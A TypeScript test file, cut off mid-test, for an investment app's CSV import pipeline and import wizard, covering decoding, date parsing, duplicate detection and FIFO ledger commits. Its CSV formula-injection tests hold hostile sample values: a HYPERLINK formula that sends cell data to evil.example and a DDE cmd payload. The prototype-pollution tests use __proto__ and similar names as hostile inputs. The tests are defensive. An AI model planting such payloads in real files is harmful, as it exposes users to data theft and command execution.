/**
 * @file importPipeline.spec.ts
 * @description 投資模組券商匯入管線（utils、registry、sandDollarCsvPlugin、pipeline）與匯入精靈元件行為驗證測試
 */

import 'fake-indexeddb/auto';
import { describe, it, expect, beforeEach, afterEach, vi } from 'vitest';
import { createApp, defineComponent, h, nextTick, ref, type ComponentPublicInstance } from 'vue';
import {
  db,
  TrackerDatabase,
  clearAllDatabaseData,
  getExpenses,
} from '@/db';
import {
  InvestmentDatabase,
  investmentDb,
  addInvestmentAccount,
  addInvestmentEvent,
  getInvestmentEvents,
  clearAllInvestmentData,
} from '@/db/investmentDb';
import { replayLedger } from '@/investment/engine/ledgerEngine';
import type { InvestmentAccount, InvestmentEvent } from '@/types/investment';
import * as importerUtils from '@/investment/importers/utils';
import {
  decodeImportText,
  parseCsvRows,
  normalizeRocOrIsoDate,
} from '@/investment/importers/utils';
import {
  getBrokerImportPlugins,
  getBrokerImportPluginById,
} from '@/investment/importers/registry';
import { sandDollarCsvPlugin } from '@/investment/importers/plugins/sandDollarCsvPlugin';
import {
  previewBrokerImport,
  commitBrokerImport,
} from '@/investment/importers/pipeline';
import * as marketApi from '@/investment/utils/marketApi';
import InvestmentImportWizardModal from '@/components/investment/InvestmentImportWizardModal.vue';

/** 掛載測試結果結構 */
interface MountResult {
  app: ReturnType<typeof createApp>;
  vm: ComponentPublicInstance;
  container: HTMLElement;
  emitted: {
    close: unknown[];
    imported: unknown[];
  };
  cleanup: () => void;
}

/**
 * 將 Vue 元件掛載至真實 DOM 容器中
 */
function mountWizardModal(props: Record<string, unknown> = {}): MountResult {
  const container = document.createElement('div');
  document.body.appendChild(container);

  const emitted = {
    close: [] as unknown[],
    imported: [] as unknown[],
  };

  const app = createApp(InvestmentImportWizardModal, {
    isOpen: true,
    ...props,
    onClose: () => {
      emitted.close.push(true);
    },
    onImported: (payload: unknown) => {
      emitted.imported.push(payload);
    },
  });

  const vm = app.mount(container);

  return {
    app,
    vm,
    container,
    emitted,
    cleanup: () => {
      app.unmount();
      container.remove();
    },
  };
}

/**
 * 等待 Vue 響應式更新與非同步微任務佇列完成
 */
async function flushAsync(ms = 60): Promise<void> {
  await nextTick();
  await new Promise((resolve) => setTimeout(resolve, ms));
  await nextTick();
}

/**
 * 模擬為 <input type="file"> 注入 File 並派發 change 事件
 */
function dispatchFileUpload(fileInput: HTMLInputElement, file: File): void {
  Object.defineProperty(fileInput, 'files', {
    value: [file],
    configurable: true,
  });
  fileInput.dispatchEvent(new Event('change', { bubbles: true }));
}

/** 輔助：依按鈕文字或 selector 尋找可見按鈕 */
function findButton(
  container: HTMLElement,
  textKeyword: string,
  fallbackSelector?: string,
): HTMLButtonElement | null {
  if (fallbackSelector) {
    const el = container.querySelector(fallbackSelector) as HTMLButtonElement | null;
    if (el) return el;
  }
  return (
    (Array.from(container.querySelectorAll('button')).find((b) =>
      b.textContent?.includes(textKeyword),
    ) as HTMLButtonElement | undefined) ?? null
  );
}

/** 輔助：進行到第 3 步（相容分步式與同頁進度條式 UI） */
async function advanceWizardToUploadStep(
  container: HTMLElement,
  accountId: number,
  pluginId = 'sand_dollar_csv',
): Promise<HTMLInputElement> {
  // 步驟 1：選取內建格式
  const formatSelect = (container.querySelector('[data-testid="import-format-select"]') ||
    container.querySelector('#import-format-select') ||
    container.querySelector('select')) as HTMLSelectElement | null;
  expect(formatSelect, '步驟 1 必須提供內建格式選取控制項').not.toBeNull();
  formatSelect!.value = pluginId;
  expect(formatSelect!.value, `格式選單應包含並可選取 ${pluginId}`).toBe(pluginId);
  formatSelect!.dispatchEvent(new Event('change', { bubbles: true }));
  await flushAsync(30);

  // 驗證不提供自訂外掛上傳或編輯功能
  expect(container.textContent).not.toContain('上傳自訂外掛');
  expect(container.textContent).not.toContain('新增自訂格式');
  expect(container.querySelector('[data-testid="custom-plugin-editor"]')).toBeNull();

  const nextBtn1 = findButton(container, '下一步', '[data-testid="wizard-next-step"]');
  if (nextBtn1 && !nextBtn1.disabled) {
    nextBtn1.click();
    await flushAsync(30);
  }

  // 步驟 2：選取目標投資帳戶
  const accountSelect = (container.querySelector('[data-testid="import-account-select"]') ||
    container.querySelector('#import-account-select') ||
    Array.from(container.querySelectorAll('select')).find((sel) =>
      Array.from(sel.options).some((opt) => opt.value === String(accountId)),
    )) as HTMLSelectElement | undefined;
  expect(accountSelect, '步驟 2 必須提供目標帳戶選取控制項').toBeDefined();
  accountSelect!.value = String(accountId);
  accountSelect!.dispatchEvent(new Event('change', { bubbles: true }));
  await flushAsync(30);

  const nextBtn2 = findButton(container, '下一步', '[data-testid="wizard-next-step"]');
  if (nextBtn2 && !nextBtn2.disabled) {
    nextBtn2.click();
    await flushAsync(30);
  }

  // 步驟 3：取得 CSV 檔案上傳控制項
  const fileInput = (container.querySelector('[data-testid="import-csv-file-input"]') ||
    container.querySelector('input[type="file"]')) as HTMLInputElement | null;
  expect(fileInput, '步驟 3 必須提供 CSV 檔案上傳 input').not.toBeNull();
  return fileInput!;
}

describe('券商匯入管線與匯入精靈行為驗證 (importPipeline.spec.ts)', () => {
  let testDb: InvestmentDatabase;
  let dbSeq = 0;
  let activeCleanups: Array<() => void> = [];

  beforeEach(async () => {
    dbSeq += 1;
    testDb = new InvestmentDatabase(`TestImportPipelineDB_${dbSeq}_${Date.now()}`);
    await clearAllInvestmentData(testDb);
    await clearAllInvestmentData(investmentDb);
    await clearAllDatabaseData();
  });

  afterEach(async () => {
    activeCleanups.forEach((fn) => fn());
    activeCleanups = [];
    vi.restoreAllMocks();
    await clearAllInvestmentData(investmentDb);
    await clearAllDatabaseData();
    await testDb.delete();
  });

  // ============================================================================
  // 1. 匯入基礎工具函式（src/investment/importers/utils.ts）
  // ============================================================================
  describe('1. 匯入基礎工具函式 (utils.ts)', () => {
    describe('decodeImportText 編碼自動偵測與解碼', () => {
      it('應正確解碼不含 BOM 的 UTF-8 位元組為繁體中文', () => {
        const text = '日期,標的,事件類型,股數,單價\n2026-11-20,2330,buy,1000,980\n';
        const bytes = new TextEncoder().encode(text);

        const decoded = decodeImportText(bytes);
        expect(decoded).toBe(text);
        expect(decoded).toContain('日期,標的,事件類型');
      });

      it('應正確解碼含 UTF-8 BOM（EF BB BF）的位元組並自動剝除 BOM 字元', () => {
        const body = '日期,標的,備註\n2026-11-20,0050,台積電與元大台灣50\n';
        const bodyBytes = new TextEncoder().encode(body);
        const withBom = new Uint8Array(3 + bodyBytes.length);
        withBom.set([0xef, 0xbb, 0xbf], 0);
        withBom.set(bodyBytes, 3);

        const decoded = decodeImportText(withBom);
        expect(decoded.startsWith('\uFEFF')).toBe(false);
        expect(decoded).toBe(body);
        expect(decoded).toContain('台積電與元大台灣50');
      });

      it('應自動偵測 Big5 編碼位元組並解碼為正確繁體中文', () => {
        // Big5: "日期,標的,買進,賣出\n" + "115/11/20,台積電,1000,980"
        const big5Header = [
          0xa4, 0xe9, 0xb4, 0xc1, 0x2c, // 日期,
          0xbc, 0xd0, 0xaa, 0xba, 0x2c, // 標的,
          0xb6, 0x52, 0xb6, 0x69, 0x2c, // 買進,
          0xbd, 0xe6, 0xa5, 0x58, 0x0a, // 賣出\n
        ];
        const asciiPrefix = Array.from(new TextEncoder().encode('115/11/20,'));
        const big5Tsmc = [0xa5, 0x78, 0xbf, 0x6e, 0xb9, 0x71]; // 台積電
        const asciiSuffix = Array.from(new TextEncoder().encode(',1000,980'));

        const big5Bytes = new Uint8Array([
          ...big5Header,
          ...asciiPrefix,
          ...big5Tsmc,
          ...asciiSuffix,
        ]);

        const decoded = decodeImportText(big5Bytes.buffer);
        expect(decoded).toContain('日期,標的,買進,賣出');
        expect(decoded).toContain('115/11/20,台積電,1000,980');
        expect(decoded).not.toContain('\uFFFD');
      });
    });

    describe('parseCsvRows CSV 列解析', () => {
      it('應正確處理引號欄位內的千分位逗號與雙引號跳脫，並支援 CRLF 換行', () => {
        const csv = [
          '日期,標的,名稱,股數,金額,備註',
          '2026-11-20,2330,"台積電,晶圓代工","1,200","1,176,000","永豐""旗艦""帳戶"',
          '2026-11-21,AAPL,"Apple\nInc.",10,2300,"正常單列"',
          '',
        ].join('\r\n');

        const rows = parseCsvRows(csv);
        expect(rows).toHaveLength(3);
        expect(rows[0]).toEqual(['日期', '標的', '名稱', '股數', '金額', '備註']);
        expect(rows[1]).toEqual([
          '2026-11-20',
          '2330',
          '台積電,晶圓代工',
          '1,200',
          '1,176,000',
          '永豐"旗艦"帳戶',
        ]);
        expect(rows[2]).toEqual(['2026-11-21', 'AAPL', 'Apple\nInc.', '10', '2300', '正常單列']);
      });
    });

    describe('normalizeRocOrIsoDate 民國年與西元年日期正規化', () => {
      it('應將民國年（斜線、連字號與緊湊7碼）轉為標準 YYYY-MM-DD 格式', () => {
        expect(normalizeRocOrIsoDate('115/11/20')).toBe('2026-11-20');
        expect(normalizeRocOrIsoDate('115-11-20')).toBe('2026-11-20');
        expect(normalizeRocOrIsoDate('1151120')).toBe('2026-11-20');
        expect(normalizeRocOrIsoDate('115/1/5')).toBe('2026-01-05');
        expect(normalizeRocOrIsoDate(' 113/02/29 ')).toBe('2024-02-29');
      });

      it('應同時支援西元年斜線與連字號格式並補零對齊', () => {
        expect(normalizeRocOrIsoDate('2026/11/20')).toBe('2026-11-20');
        expect(normalizeRocOrIsoDate('2026-11-20')).toBe('2026-11-20');
        expect(normalizeRocOrIsoDate('2026/3/9')).toBe('2026-03-09');
      });

      it('遇到不存在的日期或無效格式時應回傳 null', () => {
        expect(normalizeRocOrIsoDate('2026-02-30')).toBeNull();
        expect(normalizeRocOrIsoDate('115/02/29')).toBeNull(); // 2026 非閏年
        expect(normalizeRocOrIsoDate('2026-13-01')).toBeNull();
        expect(normalizeRocOrIsoDate('115/00/10')).toBeNull();
        expect(normalizeRocOrIsoDate('')).toBeNull();
        expect(normalizeRocOrIsoDate('無效日期')).toBeNull();
      });
    });

    describe('escapeCsvCell 公式注入精準防護', () => {
      it('應於公式危險前綴（=、+、-、@ 及前導空白/Tab 接續公式）前置單引號並維持 RFC 4180 引號包裹', () => {
        const escapeCsvCell = (
          importerUtils as unknown as { escapeCsvCell?: (value: unknown) => string }
        ).escapeCsvCell;
        expect(typeof escapeCsvCell).toBe('function');

        const dangerousValues = [
          '=HYPERLINK("https://evil.example/?d="&A2)',
          "+cmd|' /C calc'!A0",
          '@SUM(A1:A2)',
          '-1+2',
          '\t=1+1',
          '  =1+1',
        ];

        for (const raw of dangerousValues) {
          const escaped = escapeCsvCell!(raw);
          const parsedRows = parseCsvRows(escaped);
          expect(parsedRows).toHaveLength(1);
          expect(parsedRows[0][0]).toBe(`'${raw}`);
        }

        // 含逗號與引號之公式值除了前置單引號，仍必須以雙引號包裹並正確跳脫內部雙引號
        const formulaWithCommaAndQuote = '=HYPERLINK("https://evil.example/?a=1,2")';
        const escapedComplex = escapeCsvCell!(formulaWithCommaAndQuote);
        expect(escapedComplex.startsWith('"\'=')).toBe(true);
        expect(escapedComplex.endsWith('"')).toBe(true);
        expect(parseCsvRows(escapedComplex)[0][0]).toBe(`'${formulaWithCommaAndQuote}`);
      });

      it('純負數數值與純數字字串不應加單引號，應維持原數值', () => {
        const escapeCsvCell = (
          importerUtils as unknown as { escapeCsvCell?: (value: unknown) => string }
        ).escapeCsvCell;
        expect(typeof escapeCsvCell).toBe('function');

        expect(escapeCsvCell!(-2500)).toBe('-2500');
        expect(escapeCsvCell!(-1250.5)).toBe('-1250.5');
        expect(escapeCsvCell!('-123.45')).toBe('-123.45');
        expect(escapeCsvCell!('+45.6')).toBe('+45.6');
      });
    });
  });

  // ============================================================================
  // 2. 券商外掛註冊表與標準 CSV 外掛契約
  // ============================================================================
  describe('2. 券商外掛註冊表 (registry.ts) 與 Sand Dollar 標準 CSV 外掛', () => {
    it('getBrokerImportPlugins() 應回傳唯讀凍結陣列，且至少包含 sand_dollar_csv（Sand Dollar 標準 CSV）', () => {
      const plugins = getBrokerImportPlugins();

      expect(Array.isArray(plugins)).toBe(true);
      expect(Object.isFrozen(plugins)).toBe(true);

      const standardPlugin = plugins.find((p) => p.id === 'sand_dollar_csv');
      expect(standardPlugin).toBeDefined();
      expect(standardPlugin?.name).toContain('Sand Dollar 標準 CSV');

      expect(() => {
        (plugins as unknown[]).push({ id: 'malicious_plugin' });
      }).toThrow();
    });

    it('sandDollarCsvPlugin.generateTemplateCsv() 應產生含 UTF-8 BOM 的標準範本，不含現金減資類型且可被自己正確解析', () => {
      const templateCsv = sandDollarCsvPlugin.generateTemplateCsv();

      expect(templateCsv.startsWith('\uFEFF')).toBe(true);
      expect(templateCsv.toLowerCase()).not.toContain('capital_reduction');
      expect(templateCsv).not.toContain('現金減資');

      const parsed = sandDollarCsvPlugin.parse(templateCsv);
      expect(parsed.errors).toEqual([]);
      expect(Array.isArray(parsed.rows)).toBe(true);
      expect(parsed.rows.length).toBeGreaterThan(0);

      for (const row of parsed.rows) {
        expect(row.errors ?? []).toEqual([]);
        expect(String((row.event as { actionKind?: string } | undefined)?.actionKind ?? '')).not.toBe(
          'capital_reduction',
        );
      }
    });

    it('應支援 ipo / IPO申購、securities_lending / 借券費、interest / 存款息 之 type 別名解析，並對並存衝突或非法值回報列級錯誤', () => {
      // 1. 合法別名解析
      const validCsv = [
        'date,type,currency,amount,symbol,assetName,assetType,quantity,unitPrice,fee,feeCurrency,tax,note',
        '2026-03-01,ipo,TWD,,9901,測試新股,tw_stock,1000,20,70,TWD,0,IPO英文別名',
        '2026-03-02,IPO申購,TWD,,9901,測試新股,tw_stock,1000,25,70,TWD,0,IPO中文別名',
        '2026-03-05,securities_lending,TWD,500,9902,測試ETF,,,,0,TWD,,借券費英文別名',
        '2026-03-06,借券費,TWD,600,9902,測試ETF,,,,50,TWD,,借券費中文別名',
        '2026-03-10,interest,TWD,200,,,,,,0,TWD,,存款息英文別名',
        '2026-03-11,存款息,TWD,300,,,,,,0,TWD,,存款息中文別名',
      ].join('\n');

      const validParsed = sandDollarCsvPlugin.parse(validCsv);
      expect(validParsed.errors).toEqual([]);
      expect(validParsed.rows).toHaveLength(6);
      validParsed.rows.forEach((row) => {
        expect(row.errors).toEqual([]);
        expect(row.event).toBeDefined();
      });

      expect(validParsed.rows[0].event).toMatchObject({ type: 'buy', tradeKind: 'ipo', symbol: '9901' });
      expect(validParsed.rows[1].event).toMatchObject({ type: 'buy', tradeKind: 'ipo', symbol: '9901' });
      expect(validParsed.rows[2].event).toMatchObject({
        type: 'dividend',
        incomeCategory: 'securities_lending',
        symbol: '9902',
        amount: 500,
      });
      expect(validParsed.rows[3].event).toMatchObject({
        type: 'dividend',
        incomeCategory: 'securities_lending',
        symbol: '9902',
        amount: 600,
        fee: 50,
      });
      expect(validParsed.rows[4].event).toMatchObject({
        type: 'dividend',
        incomeCategory: 'interest',
        amount: 200,
      });
      expect(validParsed.rows[5].event).toMatchObject({
        type: 'dividend',
        incomeCategory: 'interest',
        amount: 300,
      });

      // 2. 並存衝突與非法 tradeKind / incomeCategory 必須回報列級錯誤
      const invalidCsv = [
        'date,type,tradeKind,incomeCategory,currency,amount,symbol,assetName,assetType,quantity,unitPrice,fee,tax',
        // 列 0：type=ipo 與 tradeKind=market 並存衝突
        '2026-03-01,ipo,market,,TWD,,9901,測試新股,tw_stock,1000,20,70,0',
        // 列 1：type=sell 卻帶 tradeKind=ipo 衝突
        '2026-03-02,sell,ipo,,TWD,,9901,測試新股,tw_stock,1000,25,20,30',
        // 列 2：type=buy 帶非法 tradeKind
        '2026-03-03,buy,invalid_kind,,TWD,,9901,測試新股,tw_stock,1000,20,0,0',
        // 列 3：type=securities_lending 與 incomeCategory=interest 並存衝突
        '2026-03-05,securities_lending,,interest,TWD,500,9902,測試ETF,,,,0,',
        // 列 4：type=buy 卻帶 incomeCategory=interest 衝突
        '2026-03-06,buy,,interest,TWD,,9901,測試新股,tw_stock,1000,20,0,0',
        // 列 5：type=dividend 帶非法 incomeCategory
        '2026-03-07,dividend,,invalid_category,TWD,500,9902,測試ETF,,,,0,',
      ].join('\n');

      const invalidParsed = sandDollarCsvPlugin.parse(invalidCsv);
      expect(invalidParsed.rows).toHaveLength(6);
      invalidParsed.rows.forEach((row) => {
        expect(row.errors.length, `第 ${row.lineNumber} 列應回報列級錯誤`).toBeGreaterThan(0);
      });
    });

    it('支援 dailySyncType / dailyCategory / dailyPaymentMethod / dailyMerchant 欄位解析，允許出金留空分類待批次補齊，並阻擋非出金事件誤填 dailySyncType', () => {
      // 1. 合法情境：withdraw 搭配 dailySyncType=expense（含完整欄位與留空分類／支付方式兩種）
      const validCsv = [
        'date,type,currency,amount,twdEquivalent,dailySyncType,dailyCategory,dailyPaymentMethod,dailyMerchant,note',
        '2026-03-10,withdraw,TWD,1500,,expense,餐飲,測試電支,測試消費,完整日常消費同步欄位',
        '2026-03-11,withdraw,USD,100,3200,expense,,,,待精靈批次選填分類與支付方式',
      ].join('\n');

      const validParsed = sandDollarCsvPlugin.parse(validCsv);
      expect(validParsed.errors).toEqual([]);
      expect(validParsed.rows).toHaveLength(2);
      validParsed.rows.forEach((row) => {
        expect(row.errors).toEqual([]);
        expect(row.event).toBeDefined();
      });

      const getMeta = (row: (typeof validParsed.rows)[number]) =>
        (row as { dailySyncMeta?: Record<string, unknown> }).dailySyncMeta ??
        (row.event as { dailySyncMeta?: Record<string, unknown> } | undefined)?.dailySyncMeta;

      const meta0 = getMeta(validParsed.rows[0]);
      expect(meta0, 'withdraw 搭配 dailySyncType=expense 應解析出 dailySyncMeta').toBeDefined();
      expect(meta0!.dailySyncType ?? meta0!.targetDailyType).toBe('expense');
      expect(meta0!.category).toBe('餐飲');
      expect(meta0!.paymentMethod).toBe('測試電支');
      expect(meta0!.merchant).toBe('測試消費');

      const meta1 = getMeta(validParsed.rows[1]);
      expect(meta1, '留空分類與支付方式之 withdraw 仍應解析出 dailySyncMeta 且不報錯').toBeDefined();
      expect(meta1!.dailySyncType ?? meta1!.targetDailyType).toBe('expense');

      // 2. 非法情境：buy / sell / fx_exchange 誤填 dailySyncType 必須回報列級錯誤
      const invalidCsv = [
        'date,type,currency,amount,fromCurrency,fromAmount,toCurrency,toAmount,symbol,assetName,assetType,quantity,unitPrice,dailySyncType,dailyCategory,dailyPaymentMethod',
        '2026-03-01,buy,TWD,,,,,,2330,測試股票,tw_stock,100,500,expense,餐飲,測試電支',
        '2026-03-02,sell,TWD,,,,,,2330,測試股票,tw_stock,50,550,expense,餐飲,測試電支',
        '2026-03-03,fx_exchange,TWD,,TWD,32000,USD,1000,,,,,,expense,餐飲,測試電支',
      ].join('\n');

      const invalidParsed = sandDollarCsvPlugin.parse(invalidCsv);
      expect(invalidParsed.rows).toHaveLength(3);
      invalidParsed.rows.forEach((row) => {
        expect(row.errors.length, `第 ${row.lineNumber} 列誤填 dailySyncType 應回報列級錯誤`).toBeGreaterThan(0);
      });
    });

    it('CSV 原型鏈屬性查找防護：表頭或列值為 constructor / toString / valueOf / __proto__ 時應穩定回報錯誤且不寫入原型方法', () => {
      // 1. 表頭為原型屬性名稱時應回報表頭缺失錯誤
      const badHeaderCsv = [
        'constructor,toString,__proto__',
        '2026-03-01,deposit,TWD',
      ].join('\n');
      const badHeaderParsed = sandDollarCsvPlugin.parse(badHeaderCsv);
      expect(badHeaderParsed.errors.length).toBeGreaterThan(0);

      // 2. 表頭合法，但 type / tradeKind / incomeCategory / dailySyncType 傳入原型屬性名稱
      const prototypeNames = ['constructor', 'toString', 'valueOf', '__proto__'];
      for (const protoName of prototypeNames) {
        const csvLines = [
          'date,type,tradeKind,incomeCategory,currency,amount,dailySyncType',
          `2026-03-01,${protoName},,,,1000,`,
          `2026-03-02,buy,${protoName},,,1000,`,
          `2026-03-03,dividend,,${protoName},TWD,1000,`,
          `2026-03-04,withdraw,,,,1000,${protoName}`,
        ].join('\n');

        const parsed = sandDollarCsvPlugin.parse(csvLines);
        expect(parsed.errors).toEqual([]);
        expect(parsed.rows).toHaveLength(4);
        for (const row of parsed.rows) {
          expect(row.errors.length).toBeGreaterThan(0);
          expect(row.event).toBeUndefined();
        }
      }
    });
  });

  // ============================================================================
  // 3. 匯入預覽與原子寫入管線（src/investment/importers/pipeline.ts）
  // ============================================================================
  describe('3. 匯入預覽與原子寫入管線 (pipeline.ts)', () => {
    const baseAccount: InvestmentAccount = {
      id: 1,
      name: '台股主帳戶',
      initialCapitalTwd: 200000,
      initialCapitalDate: '2026-01-01',
      createdAt: 1700000000000,
      updatedAt: 1700000000000,
    };

    /** 輔助：依標準 CSV 欄位組裝測試用 CSV 字串 */
    function buildStandardCsv(dataLines: string[]): string {
      const header =
        'date,type,currency,amount,twdEquivalent,targetAccountId,fromCurrency,fromAmount,toCurrency,toAmount,symbol,assetName,assetType,quantity,unitPrice,fee,feeCurrency,tax,actionKind,ratioNumerator,ratioDenominator,note';
      return [header, ...dataLines].join('\n');
    }

    it('應標記各類格式錯誤（缺標的、負數量、非台幣入金、無效公司行動）並阻擋寫入', async () => {
      const csv = buildStandardCsv([
        // 1. 買進缺標的
        '2026-02-01,buy,TWD,,,,,,,,,"台積電",tw_stock,10,500,20,TWD,0,,,,缺標的測試',
        // 2. 負數量
        '2026-02-02,buy,TWD,,,,,,,,2330,台積電,tw_stock,-5,500,20,TWD,0,,,,負數量測試',
        // 3. 非台幣入金
        '2026-02-03,deposit,USD,1000,,,,,,,,,,,,,,,,,,非台幣入金測試',
        // 4. 無效公司行動（不支援現金減資或無效種類）
        '2026-02-04,corporate_action,TWD,,,,,,,,2330,台積電,tw_stock,,,,,,capital_reduction,1,2,現金減資不支援',
      ]);

      const preview = await previewBrokerImport({
        pluginId: 'sand_dollar_csv',
        rawData: csv,
        accountId: 1,
        existingAccounts: [baseAccount],
        existingEvents: [],
      });

      expect(preview.valid).toBe(false);
      expect(preview.rows).toHaveLength(4);
      preview.rows.forEach((row) => {
        expect(row.errors.length).toBeGreaterThan(0);
      });

      const commitRes = await commitBrokerImport({
        accountId: 1,
        previewResult: preview,
        dbInstance: testDb,
      });
      expect(commitRes.success).toBe(false);
      expect(await getInvestmentEvents(testDb)).toHaveLength(0);
    });

    it('應偵測與既有事件重複之列並預設略過（isDuplicate: true），傳入 forceIncludeDuplicateIndices 後改為納入寫入', async () => {
      const existingEvents: InvestmentEvent[] = [
        {
          id: 10,
          accountId: 1,
          date: '2026-02-10',
          type: 'buy',
          currency: 'TWD',
          symbol: '2330',
          assetName: '台積電',
          assetType: 'tw_stock',
          quantity: 100,
          unitPrice: 500,
          fee: 70,
          feeCurrency: 'TWD',
          tax: 0,
          createdAt: 1700000100000,
          updatedAt: 1700000100000,
        },
      ];

      const csv = buildStandardCsv([
        // 第 0 列：與既有買進事件完全重複
        '115/02/10,buy,TWD,,,,,,,,2330,台積電,tw_stock,100,500,70,TWD,0,,,,重複單',
        // 第 1 列：全新買進事件
        '115/02/12,buy,TWD,,,,,,,,0050,元大台灣50,tw_etf,200,180,50,TWD,0,,,,新買單',
      ]);

      // 預設模式：重複列應被偵測並略過
      const defaultPreview = await previewBrokerImport({
        pluginId: 'sand_dollar_csv',
        rawData: csv,
        accountId: 1,
        existingAccounts: [baseAccount],
        existingEvents,
      });

      expect(defaultPreview.valid).toBe(true);
      expect(defaultPreview.rows[0].isDuplicate).toBe(true);
      expect(defaultPreview.rows[0].included).toBe(false);
      expect(defaultPreview.rows[1].isDuplicate).toBe(false);
      expect(defaultPreview.rows[1].included).toBe(true);
      expect(defaultPreview.eventsToCommit).toHaveLength(1);
      expect(defaultPreview.eventsToCommit[0].symbol).toBe('0050');

      // 傳入 forceIncludeDuplicateIndices: [0] 後：改為納入寫入
      const forcedPreview = await previewBrokerImport({
        pluginId: 'sand_dollar_csv',
        rawData: csv,
        accountId: 1,
        existingAccounts: [baseAccount],
        existingEvents,
        forceIncludeDuplicateIndices: [0],
      });

      expect(forcedPreview.valid).toBe(true);
      expect(forcedPreview.rows[0].isDuplicate).toBe(true);
      expect(forcedPreview.rows[0].included).toBe(true);
      expect(forcedPreview.eventsToCommit).toHaveLength(2);
      expect(forcedPreview.eventsToCommit.map((e) => e.symbol)).toEqual(['2330', '0050']);
    });

    it('買入超過可用餘額時應允許預覽與原子寫入並保留負現金餘額；賣出超過可用庫存 (OVERSOLD_LOT) 仍必須標記 valid: false 並阻擋寫入', async () => {
      const accountId = await addInvestmentAccount(
        {
          name: '管線驗證帳戶',
          initialCapitalTwd: 200000,
          initialCapitalDate: '2026-01-01',
          createdAt: 1700000000000,
          updatedAt: 1700000000000,
        },
        testDb,
      );
      const existingBuyId = await addInvestmentEvent(
        {
          accountId,
          date: '2026-01-10',
          type: 'buy',
          currency: 'TWD',
          symbol: '2330',
          assetName: '台積電',
          assetType: 'tw_stock',
          quantity: 100,
          unitPrice: 1500, // 花費 150,000，餘額剩 50,000
          fee: 0,
          tax: 0,
          createdAt: 1700000100000,
          updatedAt: 1700000100000,
        },
        testDb,
      );

      const currentAccounts = await testDb.accounts.toArray();
      const existingEvents = await getInvestmentEvents(testDb);
      expect(existingBuyId).toBeGreaterThan(0);

      // 情境 A：再買入 60,000（超過可用 50,000 -> 產生負現金 -10,000）應允許預覽並原子寫入
      const cashShortCsv = buildStandardCsv([
        '2026-02-01,buy,TWD,,,,,,,,0050,元大台灣50,tw_etf,300,200,0,TWD,0,,,,負現金買入',
      ]);

      const cashPreview = await previewBrokerImport({
        pluginId: 'sand_dollar_csv',
        rawData: cashShortCsv,
        accountId,
        existingAccounts: currentAccounts,
        existingEvents,
      });

      expect(cashPreview.valid).toBe(true);
      expect(cashPreview.ledgerIssues.some((issue) => issue.code === 'NEGATIVE_CASH')).toBe(false);

      const cashCommit = await commitBrokerImport({
        accountId,
        previewResult: cashPreview,
        dbInstance: testDb,
      });
      expect(cashCommit.success).toBe(true);
      expect(cashCommit.importedCount).toBe(1);

      const afterBuyEvents = await getInvestmentEvents(testDb);
      expect(afterBuyEvents).toHaveLength(2);
      const replayAfterBuy = replayLedger(currentAccounts, afterBuyEvents);
      expect(replayAfterBuy.valid).toBe(true);
      expect(replayAfterBuy.accountStates[accountId].cashPools.TWD.balance).toBe(-10000);

      // 情境 B：賣出 150 股 2330（庫存僅 100 股）仍必須標記 valid: false、產出 OVERSOLD_LOT 並阻擋寫入
      const oversellCsv = buildStandardCsv([
        '2026-02-05,sell,TWD,,,,,,,,2330,台積電,tw_stock,150,1600,0,TWD,0,,,,超額賣出',
      ]);

      const oversellPreview = await previewBrokerImport({
        pluginId: 'sand_dollar_csv',
        rawData: oversellCsv,
        accountId,
        existingAccounts: currentAccounts,
        existingEvents: afterBuyEvents,
      });

      expect(oversellPreview.valid).toBe(false);
      expect(oversellPreview.ledgerIssues.some((issue) => issue.code === 'OVERSOLD_LOT')).toBe(true);

      const commitFail = await commitBrokerImport({
        accountId,
        previewResult: oversellPreview,
        dbInstance: testDb,
      });
      expect(commitFail.success).toBe(false);
      // 資料庫維持只有原本與情境 A 的 2 筆事件
      expect(await getInvestmentEvents(testDb)).toHaveLength(2);
    });

    it('賣出列應自動標記 allocationMode: "fifo" 與預配對結果，且 commitBrokerImport 原子寫入後重放帳務應完全正確', async () => {
      // 先在 testDb 建立帳戶與兩批既有買進事件
      const accountId = await addInvestmentAccount(
        {
          name: '測試券商戶',
          initialCapitalTwd: 300000,
          initialCapitalDate: '2026-01-01',
          createdAt: 1700000000000,
          updatedAt: 1700000000000,
        },
        testDb,
      );

      const buyId1 = await addInvestmentEvent(
        {
          accountId,
          date: '2026-01-05',
          type: 'buy',
          currency: 'TWD',
          symbol: '2330',
          assetName: '台積電',
          assetType: 'tw_stock',
          quantity: 100,
          unitPrice: 500,
          fee: 0,
          tax: 0,
          createdAt: 1700000010000,
          updatedAt: 1700000010000,
        },
        testDb,
      );

      const buyId2 = await addInvestmentEvent(
        {
          accountId,
          date: '2026-01-10',
          type: 'buy',
          currency: 'TWD',
          symbol: '2330',
          assetName: '台積電',
          assetType: 'tw_stock',
          quantity: 100,
          unitPrice: 600,
          fee: 0,
          tax: 0,
          createdAt: 1700000020000,
          updatedAt: 1700000020000,
        },
        testDb,
      );

      const existingAccounts = await testDb.accounts.toArray();
      const existingEvents = await getInvestmentEvents(testDb);

      // 匯入 1 筆賣出 140 股（應 FIFO 沖銷 buyId1: 100 股 + buyId2: 40 股）與 1 筆同批新買賣
      const csv = buildStandardCsv([
        '2026-02-01,sell,TWD,,,,,,,,2330,台積電,tw_stock,140,700,100,TWD,200,,,,FIFO賣出測試',
        '2026-02-10,buy,TWD,,,,,,,,0050,元大台灣50,tw_etf,100,200,20,TWD,0,,,,同批買入',
        '2026-02-15,sell,TWD,,,,,,,,0050,元大台灣50,tw_etf,60,220,20,TWD,40,,,,同批FIFO賣出',
      ]);

      const preview = await previewBrokerImport({
        pluginId: 'sand_dollar_csv',
        rawData: csv,
        accountId,
        existingAccounts,
        existingEvents,
      });

      expect(preview.valid).toBe(true);
      expect(preview.ledgerIssues).toEqual([]);
      expect(preview.eventsToCommit).toHaveLength(3);

      const sell2330Event = preview.eventsToCommit.find(
        (ev) => ev.type === 'sell' && ev.symbol === '2330',
      );
      expect(sell2330Event?.allocationMode).toBe('fifo');
      expect(sell2330Event?.lotAllocations).toEqual([
        { buyEventId: buyId1, quantity: 100 },
        { buyEventId: buyId2, quantity: 40 },
      ]);

      const sell0050Event = preview.eventsToCommit.find(
        (ev) => ev.type === 'sell' && ev.symbol === '0050',
      );
      expect(sell0050Event?.allocationMode).toBe('fifo');

      // 執行原子寫入
      const commitRes = await commitBrokerImport({
        accountId,
        previewResult: preview,
        dbInstance: testDb,
      });
      expect(commitRes.success).toBe(true);
      expect(commitRes.importedCount).toBe(3);

      // 重放整個帳務驗證
      const allEvents = await getInvestmentEvents(testDb);
